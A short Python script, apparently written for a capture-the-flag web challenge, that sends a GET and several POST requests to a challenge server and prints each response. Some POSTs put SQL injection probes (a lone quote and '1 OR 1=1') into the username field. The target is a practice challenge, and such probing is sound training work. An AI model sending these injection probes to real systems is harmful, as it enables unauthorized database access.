#!/usr/bin/env python3
import re

import requests

BASE = "http://challenges.ringzer0ctf.com:10326/"

for method, data in [
    ("GET", None),
    ("POST", {"username": "1"}),
    ("POST", {"username": "admin"}),
    ("POST", {"username": "'"}),
    ("POST", {"username": "1 OR 1=1"}),
]:
    try:
        if method == "GET":
            r = requests.get(BASE, timeout=8)
        else:
            r = requests.post(BASE, data=data, timeout=8)
        text = re.sub(r"\s+", " ", r.text)
        print("==", method, data, r.status_code, r.url, len(r.content))
        print(text[:800])
    except Exception as e:
        print("ERR", method, data, type(e).__name__, e)
